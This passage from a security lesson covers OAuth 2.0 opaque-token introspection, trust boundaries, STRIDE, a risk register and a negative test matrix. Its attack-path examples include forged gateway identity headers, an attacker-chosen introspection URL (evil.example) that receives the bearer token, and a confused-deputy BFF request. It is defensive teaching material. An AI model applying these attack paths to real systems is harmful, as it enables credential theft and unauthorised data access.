### 16.3. Exact Match Beats “Looks Similar”

Wrong:

```text
if audience.startsWith("https://api.orders.example"):
    allow()
```

An audience can look similar yet point to a different Resource Server. Audience identifiers must be compared per **exact contract**, never prefixes or substrings.

## 17. Temporal Boundaries: Expiration, Revocation, and In-Flight Requests

Threat models must account for **time**. A token can be valid at `T0` and invalid at `T1`.

| Timestamp | State or Event | What RS Must Consider |
| --- | --- | --- |
| `T0` | AS issues token | Client receives `expires_in` and grant permissions |
| `T1` | RS introspects token | Evidence of `active` at this instant |
| `T2` | AS revokes token | Authoritative state changes |
| `T3` | RS reads cached `active: true` | May be stale compared to AS |
| `T4` | Cache expires TTL or invalidation hits | RS must re-verify/deny per fresh state |
| `T5` | Token reaches `exp` | Reject expired tokens per policy |

### 17.1. Expiring Differs from Expired

Clients may refresh early per `expires_in` or internal deadlines to avoid 401s. Yet RS must never trust client-declared lifetimes. With opaque tokens, `exp` in introspection is optional per RFC 7662; when present, use exact **Unix seconds** and prevent caches from outliving expiration.

### 17.2. What About Already-Authorized In-Flight Requests?

If a token is revoked mid-execution of a long-running request, OAuth has no universal rule auto-rolling back business logic. Define **authorization checkpoints** (request start, pre-commit, before releasing sensitive data, when spawning background jobs) per risk and business semantics.

An access token verified at request start is not a perpetual license for every async job spawned afterward.

## 18. STRIDE: Questioning Every Trust Boundary

**STRIDE** categorizes threats: **Spoofing, Tampering, Repudiation, Information Disclosure, Denial of Service, Elevation of Privilege**. Do not force every bug into a single category; the goal is missing no major attack class.

| STRIDE | Example Boundary | Scenario | Primary Control |
| --- | --- | --- | --- |
| **S — Spoofing** | Gateway → RS | Attacker self-sends `X-Verified-User: admin` | Authenticated gateway identity, strip headers, no bypass |
| **S — Spoofing** | RS → AS | Introspection endpoint swapped to fake host | Pinned AS configuration, TLS hostname verification |
| **T — Tampering** | AS → RS | `active`/`scope` modified in transit | Protected channel, response validation; signed profile if used |
| **T — Tampering** | Control plane → cache | Old revoke event deletes newer deny | Authenticated/versioned events, tombstone precedence |
| **R — Repudiation** | Admin revoke action | Cannot identify who revoked token | Operation ID, authorization audits, immutable metadata |
| **I — Disclosure** | Gateway → logs | Raw Bearer token logged | Redaction, data minimization, access control |
| **I — Disclosure** | Browser → BFF/SPA | XSS extracts token from storage | BFF, CSP, input sanitization, token lifecycle |
| **D — DoS** | RS → introspection | Random tokens cause AS query storm | Rate limits, timeouts, bounded cache, AS capacity |
| **D — DoS** | Security action API | Attacker spoofs signal revoking others' tokens | Strong auth/RBAC, rate limits, severity thresholds |
| **E — Privilege** | Metadata → Orders DB | `orders.read` token reads another tenant's order | Object-level authorization, tenant-aware policies |
| **E — Privilege** | BFF → downstream API | BFF tricked into forwarding token to another target | Destination allowlist, audience checks, SSRF defenses |
| **E — Privilege** | JWT verifier | RS trusts wrong key/issuer/alg | Issuer-bound JWKS, alg allowlist, signature + claims validation |

### 18.1. Do Not Just Write “Use TLS” for Every Risk

TLS protects the channel between two **properly identified** endpoints. It **does not** prevent:

- Clients sending spoofed data/headers over a valid TLS connection.
- XSS sending requests with session permissions.
- Gateway backends being bypassed over alternate network paths.
- AS returning active metadata for a **wrong-audience** token.
- An active cache becoming stale post-revocation.
- Valid users reading another tenant's data via BOLA.
- Over-privileged BFFs tricked into calling attacker-specified URLs.

Every risk needs its own **dedicated mechanism, owner, and verification tests**.

## 19. Attack Path Example: Forged Verified-Identity Header

Suppose an architecture:

```text
Internet -> Gateway (introspects token) -> Orders backend
```

The backend trusts `X-Verified-User`, `X-Scopes` from the gateway. A backend endpoint is accidentally exposed directly.

### Attack Chain

1. Attacker discovers the direct backend address.
2. Attacker sends a request straight to the backend, bypassing the gateway.
3. Attacker adds `X-Verified-User=admin` and `X-Scopes=orders.read`.
4. Backend trusts headers without authenticating gateway identity.
5. Backend loads orders and skips real principal verification.

**Mis-crossed trust boundary:** untrusted Internet data was **promoted to verified identity** at the backend.

### Closing the Attack Path

- Close direct network bypass paths or require backends to authenticate gateway service identities.
- Gateway strips/overwrites client-sent identity headers.
- Backends accept only signed/authenticated contexts from registered sources.
- Backends self-introspect tokens where per-service zero-trust is required.
- Object authorization remains mandatory.

### Acceptance Test

```text
Given: direct network path to Orders backend is attempted
And: request contains forged X-Verified-User and X-Scopes
When: backend handles the request
Then: request is rejected or cannot reach backend
And: no order data is returned
```

A test calling only via the gateway with a valid token **cannot detect** this bypass bug.

## 20. Attack Path Example: Introspection Sent to a Fake AS

Suppose an RS lets clients specify the introspection endpoint name, or infers the URL from a token prefix.

### Attack Chain

```text
Attacker gửi opaque token T + issuerUrl=https://evil.example/introspect
     |
     v
RS POST token=T tới evil.example
     |
     v
Attacker thu được raw Bearer token T
     |
     +-- Có thể replay T nếu nó còn hợp lệ và chưa sender-constrained
```

**Mis-crossed boundary:** RS uses **untrusted client input** to choose the **authority** receiving credentials.

### Controls

- AS endpoints are **pinned/configured** per registered issuer.
- Never make outbound network fetches to URLs declared in tokens/request headers.
- Enforce egress allowlists and SSRF/bad-redirect defenses.
- Never forward RS Authorization headers across redirects to different hosts.
- Restrict token acceptance per issuer/resource contract.
- Monitor all introspection connections to unknown hosts.

### Acceptance Test

```text
Given: client sends arbitrary issuer or introspection URL
When: RS validates opaque token
Then: no outbound request reaches attacker-controlled URL
And: opaque token is never forwarded there
```

## 21. Attack Path Example: Stale Cache Overwrites Revocation

The AS revokes token T and emits an event to the RS. An older introspection response still in flight arrives after the event.

### What Goes Wrong?

```text
T0 RS introspects T, AS reads active=true
T1 AS commits revoke(T)
T2 RS receives revoke event, marks DENY
T3 Older introspection response active=true arrives
T4 Cache setter overwrites DENY with ALLOW  // CRITICAL BUG
```

**Mis-crossed boundary:** **older** evidence overwrites **newer** authoritative state.

### Controls

- Deny overlays/tombstones take precedence over older `active: true`.
- Events carry versions/sequences where infrastructure supports; idempotent consumers.
- Coordinate introspection cache and revocation store.
- Finite TTL never exceeding `exp`.
- Test reordering/delays between introspection and revocation across replicas.

**Never assume event brokers deliver strictly in order across every partition/region**. Threat models must state actual consistency assumptions.

## 22. Attack Path Example: Cross-Audience Confused Deputy

A legitimate user holds a token:

```json
{
  "active": true,
  "aud": "https://api.orders.example",
  "scope": "orders.read"
}
```

Frontend asks BFF:

```http
POST /bff/fetch HTTP/1.1
Content-Type: application/json

{"url":"https://api.billing.example/admin/invoices"}
```

If the BFF:

1. Accepts arbitrary URLs.
2. Attaches the Orders access token.
3. Sends the request to Billing.
4. Billing skips audience checks or has a trust bypass.

then the BFF became a **confused deputy** holding authority to transmit credentials and make unintended requests.

Block **on both sides**: BFF enforces destination allowlists/right-audience token selection; Billing always checks token audience and scope. **A secure boundary must never assume other components are infallible**.

## 23. Safe Design Example: Orders API Validating Opaque Tokens

```mermaid
sequenceDiagram
    autonumber
    participant C as Browser/BFF/Client
    participant G as API Gateway
    participant R as Orders RS
    participant A as Authorization Server
    participant D as Orders DB
    C->>G: Bearer opaque token T hoặc session đã chuyển đổi hợp lệ
    G->>R: Authenticated request/token/context
    R->>A: POST /introspect(T), RS caller authentication
    A-->>R: active, aud, scope, exp, cnf nếu có
    R->>R: Validate exact metadata và sender proof nếu cần
    R->>D: Lookup order theo principal/tenant policy
    D-->>R: Order + ownership/ACL
    R->>R: Authorize action trên object
    R-->>G: 200/401/403/404/503
    G-->>C: Response đã lọc
```

Simplified diagram highlighting boundaries; RS may use unexpired introspection caches or delegate partial validation to the gateway under verified trust contracts. **Never treat AS token issuance as proof the user is allowed to view an object**.

### 23.1. RS Authorization Pseudocode

```text
function authorizeOrdersRequest(request, route):
    token = parseExactlyOneBearerToken(request)

    if token is missing or malformed:
        return 401

    if authoritativeLocalDenySet.contains(safeFingerprint(token)):
        return 401

    metadata = trustedIntrospectionOrUnexpiredCache(
        token = token,
        issuer = route.configuredIssuer,
        callerContext = route.configuredResourceIdentity
    )

    if metadata unavailable due to dependency error:
        return 503

    if metadata.active is not exactly boolean true:
        return 401

    if !audienceMatchesExactly(metadata.aud, route.expectedAudience):
        return 401

    if !scopeSetContains(metadata.scope, route.requiredScope):
        return 403

    if !tokenTimeAndSenderBindingValid(metadata, request, route):
        return 401

    if authoritativeLocalDenySet.contains(safeFingerprint(token)):
        return 401

    principal = verifiedPrincipal(metadata)
    resource = ordersRepository.findById(request.orderId)

    if resource missing:
        return 404

    if !orderPolicy.canAct(
        principal,
        resource,
        action = route.requiredAction,
        tenant = principal.tenant
    ):
        return 403 or 404 according to concealment policy

    return allowWithPrincipalAndResource(principal, resource)
```

This is **conceptual pseudocode**, not a replacement for tested OAuth/introspection libraries. Additional implementation needs:

- Size/timeout limits on inputs, introspection JSON, and networking.
- Route-specific CORS/CSRF/headers.
- Cache state consistency meeting revocation targets.
- Multi-issuer routing from **trusted configuration**, never tokens.
- Replay protection for DPoP proofs if used.
- Idempotency for side-effecting business operations.
- Never logging raw Bearer tokens.
- Accurate HTTP error mapping per RFC 6750 and API contracts.

### 23.2. Sample Policy

```yaml
# Cấu hình minh họa; không phải schema tiêu chuẩn.
issuers:
  primary:
    issuer: https://auth.example
    introspection_url: https://auth.example/oauth2/introspect
    caller_identity_ref: vault://prod/orders/introspection-client

resources:
  orders:
    expected_audience: https://api.orders.example
    routes:
      GET /v1/orders/{id}:
        required_scope: orders.read
        object_policy: order.read
        require_sender_constraint: false
      POST /v1/orders:
        required_scope: orders.write
        object_policy: order.create
        require_sender_constraint: true

introspection_cache:
  max_positive_ttl_seconds: 15
  never_exceed_token_exp: true
  fail_closed_when_no_valid_metadata: true
  revoke_event_invalidation: true

gateway:
  backend_identity_required: true
  strip_untrusted_identity_headers: true
  disallow_direct_backend_access: true
```

Numbers like **15 seconds** are illustrative. Tune them to **revoke-to-deny SLOs, data sensitivity, AS capacity, and real architecture**.

## 24. Prioritizing Risks in the Threat Model

Do not rank solely by “which bug sounds scariest”. A risk register must record **attack preconditions**, **impact**, **likelihood**, **existing controls**, and **test evidence**.

| Risk ID | Description | Potential Impact | Illustrative Priority |
| --- | --- | --- | --- |
| R-01 | Gateway bypass + trusting identity headers | Take over access across multiple APIs | Very high |
| R-02 | RS sends tokens to client-chosen introspection URL | Bearer credential leak and SSRF | Very high |
| R-03 | RS checks only `active`, skipping audience | Cross-Resource-Server token abuse | Very high |
| R-04 | Missing BOLA/tenant isolation | Read/alter other tenants' data | Very high |
| R-05 | `active` cache outlives revocation SLO | Revoked tokens stay usable | High depending on data |
| R-06 | RS fails open on AS timeout | Unverified tokens passed through | Very high |
| R-07 | Raw tokens in telemetry | Credential leakage and replay | High |
| R-08 | DPoP proof skips `ath`/`jkt` verification | Sender constraint bypass | High |
| R-09 | Multi-issuer cache lacks namespace isolation | Identity/authority confusion | High |
| R-10 | Auto-revoking user entirely on IP shift alone | False-positive DoS | Medium/high per scale |

**Table priorities are educational assumptions**, not real assessments for any specific company. With real data, score using impact/likelihood scales, user counts, sensitivity, exposure, exploitability, and detection/recovery.

### 24.1. Attaching Owners and Evidence

A risk record may include:

```yaml
risk_id: R-03
boundary: AS introspection metadata -> Orders authorization
threat: Cross-audience token acceptance
asset: Orders API and tenant data
attack_precondition: Attacker has a valid token for a different resource
expected_invariant: "Orders accepts only exact audience https://api.orders.example"
control_owner: Orders backend team
controls:
  - exact_audience_validation
  - negative_authorization_tests
validation:
  - token_for_billing_must_be_rejected_by_orders
status: open_for_assessment
```

This template aids **threat model reasoning**, without creating extra risk-record files or modifying other lesson metadata.

## 25. Test Matrix per Trust Boundary

| ID | Boundary / Test Case | Expected Result |
| --- | --- | --- |
| TB-01 | Browser sends self-declared `X-User-Id: admin` | Backend distrusts self-declared header |
| TB-01 | SPA bundle contains client secret | Security review blocks hardcoded secret |
| TB-01 | XSS tries reading HttpOnly BFF session cookie | JS cannot read cookie directly; XSS use-session threat still assessed |
| TB-01 | Cookie-backed POST missing CSRF proof per policy | Rejected |
| TB-01 | Wrong authorization callback `state` | OAuth response rejected |
| TB-02 | API request missing token on protected route | 401 |
| TB-02 | Request passes token in URL instead of header | API does not accept leaky channel by default |
| TB-02 | Valid CORS origin yet wrong-audience token | RS still rejects |
| TB-02 | Gateway rate limit exceeded | Blocked per policy, no backend bypass |
| TB-03 | Direct backend access bypassing gateway | Unreachable or blocked by authentication |
| TB-03 | Client sends spoofed `X-Verified-User` through gateway | Gateway strips/overwrites; backend rejects spoof |
| TB-03 | Unauthenticated gateway→backend channel | Untrusted identity context rejected |
| TB-03 | Backend receives forwarded headers from untrusted client | Not used to build trusted external URIs |
| TB-04 | BFF proxy receives attacker-specified URL | Token never sent to URLs outside allowlist |
| TB-04 | BFF forwards Orders token to Billing | BFF/RS rejects wrong audience |
| TB-04 | Backend follows cross-host HTTP redirect with Authorization header | Token not leaked to off-policy destination |
| TB-05 | Client-supplied introspection URL | RS never sends tokens to that URL |
| TB-05 | Invalid AS certificate/hostname | RS rejects without skipping TLS validation |
| TB-05 | Invalid RS caller introspection credential | Access denied; dependency error reported |
| TB-05 | Compromised RS tries introspecting another client's token | Least-privilege caller policy blocks |
| TB-06 | HTTP 200 + `active: false` | RS rejects |
| TB-06 | HTTP 200 + `active: "true"` | RS rejects wrong type |
| TB-06 | Response missing `active` | RS rejects |
| TB-06 | Billing `aud` token sent to Orders | RS rejects |
| TB-06 | Token with `orders.readall` scope hits `orders.read` route | Exact scope matching rejects |
| TB-06 | Metadata response missing mandatory policy fields | RS rejects |
| TB-06 | AS HTTP 5xx/timeout, no valid cache | RS fails closed; dependency error |
| TB-06 | Signed introspection response has bad signature | Metadata unused |
| TB-06 | Signed response valid signature yet `active: false` | RS rejects |
| TB-07 | Valid token yet user swaps `orderId` to another owner | 403/404 per policy |
| TB-07 | Tenant A admin reads Tenant B data | Disallowed absent cross-tenant rights |
| TB-07 | User passes `tenantId` in body and API uses it as auth | Test detects and rejects |
| TB-07 | Object permission cache omits tenant | No cross-tenant permission leaks/sharing |
| TB-08 | Expired token while positive cache still live | Cache never exceeds `exp` |
| TB-08 | Newly revoked token, un-invalidated cache | Measure revoke-to-deny vs. SLO |
| TB-08 | Stale active introspection arrives after revoke event | Newer deny wins |
| TB-08 | Cached context for issuer A used on issuer B | Rejected |
| TB-08 | One region caches stale while another already denies | Detects propagation gap |
| TB-09 | Revoke event from unauthenticated source | RS/AS ignores event |
| TB-09 | Older event arrives after newer event | Does not resurrect token |
| TB-09 | Low-privilege user calls admin revoke endpoint | Rejected |
| TB-09 | RFC 7009 returns HTTP 200 | Does not assume all RSs already deny |
| TB-10 | Gateway logs full Authorization header | Security test detects and blocks |
| TB-10 | Trace contains refresh token/client secret | Redaction strips credentials |
| Sender | DPoP token missing proof, Bearer fallback | Rejected |
| Sender | DPoP `jkt` mismatches proof key | Rejected |
| Sender | DPoP wrong `ath`, `htu`, or `htm` | Rejected |
| Sender | DPoP `jti` replayed across two replicas | Blocked per anti-replay policy |
| Sender | mTLS token bound to cert C1 used with cert C2 | Rejected even if C2 has trusted CA |
| Sender | Proxy passes gateway cert instead of client cert | Test catches trust context bug |
| Lifecycle | Refresh token reused across two BFF replicas | Detection/coordinator handles per policy |
| Lifecycle | Logout clears only browser cookie while server session stays active | Test detects flaw |
| Lifecycle | Active token yet grant/session revoked per policy | RS/AS denies per updated state |
| Resilience | AS outage + expired cache | RS does not fail open |
| Resilience | Token temporarily logged in exception/error during AS timeout | Credentials never logged |

Meaningful tests must **send requests along every path an attacker can reach**, including direct backend paths, secondary routes, cross-region proxies, and intentionally stale caches. Testing only happy paths where “valid token returns 200” proves nothing about trust boundary safety.

## 26. Tabletop Exercise: Reviewing a New System Before Production

Suppose a team is about to deploy a dashboard with a BFF, gateway, and Orders RS. Answer sequentially:

**Question 1 — Where is the token?** Can the browser read access tokens? If not, what session cookie does the BFF use, where is the session store, and how are XSS/CSRF handled?

**Question 2 — Who validates tokens?** Does the gateway introspect and forward verified context, or does Orders self-introspect? Are there network paths skipping that step?

**Question 3 — Who picks the AS?** Do introspection endpoints come from trusted config or can clients influence them? In multi-issuer setups, can token A hit AS-B by mistake?

**Question 4 — Which metadata is mandatory?** If introspection has `active: true` yet lacks `aud`, what does Orders do? If scope exists without owner/tenant policy, does the API permit access?

**Question 5 — How soon do revocations take effect?** What is max positive cache TTL? Is there push invalidation? What do standby replicas do on disconnect?

**Question 6 — Who holds revocation authority?** What credential/role does the security service use? Can one tenant revoke another tenant?

**Question 7 — Who checks proofs?** For DPoP/mTLS, does the gateway or backend verify? If TLS terminates at the edge, how does the backend get verified client certificates?

**Question 8 — Where can secrets leak?** Have proxy access logs, APM, error trackers, and queues redacted tokens/RTs/client secrets?

**Question 9 — Are resource permission changes reflected?** If a user loses read access to an order, does the RS block even while the token stays active? Is there stale authorization caching to invalidate?

**Question 10 — What is the evidence?** Are there tests reproducing forged headers, wrong audiences, BOLA, AS outages, stale caches, and token leaks? Who owns each control?

Expected outputs are **an updated DFD, trust boundary inventory, owner-assigned risk register, and negative test suite**. This lesson does not require generating those artifacts outside the assigned Markdown.

## 27. Complete Trust Boundaries Review Checklist

1. **Draw the DFD and label every boundary**: browser, BFF, gateway, RS, AS, cache, data store, control plane, and observability.
2. **Inventory credentials and authorities**: raw access/refresh tokens, session cookies, introspection credentials, keys/certs, and revocation rights.
3. **Identify who can send data across each boundary**, including low-privilege attackers, compromised services, and bypass paths.
4. **Distrust client-declared headers**; gateway→backend must verify source and integrity.
5. **Pin AS/introspection endpoints** via trusted config, never token/request URLs.
6. **Authenticate RS during introspection**, using TLS, least privilege, and secret rotation.
7. **Parse responses strictly**: boolean `active`, contract metadata, AS errors distinct from inactive.
8. **Enforce exact audience/resource**, scopes as complete permission sets, and token profiles.
9. **Enforce object/tenant authorization** after token validation passes; prevent BOLA and wrong-context authorization caching.
10. **Prevent BFF open proxies/SSRF**: destination allowlists, never auto-forwarding tokens across arbitrary redirects/hosts.
11. **Distinguish CORS from authentication**, and maintain CSRF defenses for cookie-backed state changes.
12. **Distinguish opaque tokens from JWTs**: opaque usually introspects; JWT requires signatures/claims, never mere payload decoding.
13. **Verify sender constraints per request if enabled**: DPoP `cnf.jkt`/proof or mTLS `cnf["x5t#S256"]`/cert.
14. **Never downgrade** sender-constrained tokens to Bearer when proof is missing.
15. **Bound cache TTLs**, never exceeding `exp`, tied to issuer/caller context and revoke-to-deny SLOs.
16. **Authoritative denies beat stale allows**, handling duplicate/out-of-order events and multi-region.
17. **Fail closed when evidence is missing**: AS timeouts, expired caches, invalid metadata, proxy losing trusted identity.
18. **Authenticate and RBAC-protect the control plane**, idempotent revocations, audits, and blast-radius limits.
19. **Never log raw credentials**; redact across gateways, BFFs, RSs, ASs, queues, and error trackers.
20. **Define incident/rollback plans**: token compromises, client secret leaks, session takeovers, replay, and AS outages.
21. **Assign owners, risks, and negative tests** per boundary; test across actual bypassable paths.
22. **Re-review when architecture changes**: adding AS/RS/regions, changing proxies, token profiles, caches, grants, or key rotation.

**Conclusion:** In **OAuth 2.0 opaque access token** systems, trust boundaries arise wherever **a credential, metadata, or permission decision** passes to another component. Introspection lets the RS ask the AS about token state, yet **does not automatically make browsers trusted clients, prevent header spoofing, replace audience/scope/object authorization, or eliminate stale caches**. A practical threat model identifies **the true speaker, evidence source, timing, and scope** of every decision; it then validates boundaries with negative tests, fault tolerance, effective revocation, and audited operations.

### Standards References

- **RFC 6749 — The OAuth 2.0 Authorization Framework:** client/AS/RS roles, access/refresh tokens, grants, and scopes.
- **RFC 6750 — OAuth 2.0 Bearer Token Usage:** presenting Bearer tokens and HTTP auth errors.
- **RFC 7009 — OAuth 2.0 Token Revocation:** revocation endpoint and HTTP 200 semantics.
- **RFC 7662 — OAuth 2.0 Token Introspection:** `active`, metadata, introspection caller authorization, and protected resources.
- **RFC 7636 — Proof Key for Code Exchange (PKCE):** protecting authorization code exchange.
- **RFC 8707 — Resource Indicators for OAuth 2.0:** matching resource/audience to target APIs.
- **RFC 8693 — OAuth 2.0 Token Exchange:** issuing fresh tokens for controlled delegation/audiences.
- **RFC 8705 — OAuth 2.0 Mutual-TLS Client Authentication and Certificate-Bound Access Tokens:** mTLS sender-constraining.
- **RFC 9449 — OAuth 2.0 Demonstrating Proof of Possession (DPoP):** proofs, key binding, and replay prevention.
- **RFC 7638 — JSON Web Key (JWK) Thumbprint:** key identification for DPoP.
- **RFC 9701 — JWT Response for OAuth 2.0 Token Introspection:** JWT introspection response profile.
- **RFC 9700 — Best Current Practice for OAuth 2.0 Security:** guidance on trust, refresh tokens, binding, and token security.
- **RFC 8725 — JSON Web Token Best Current Practices:** issuer/algorithm/profile confusion when using JWTs.
- **OWASP API Security Top 10:** Broken Object Level Authorization and common API risks.
- **OWASP Threat Modeling Cheat Sheet:** identifying assets, data flows, and trust boundaries.
- **OWASP Session Management Cheat Sheet:** session cookies, invalidation, and session handling.
- **OWASP Logging Cheat Sheet:** curbing credential exposure via telemetry and logs.
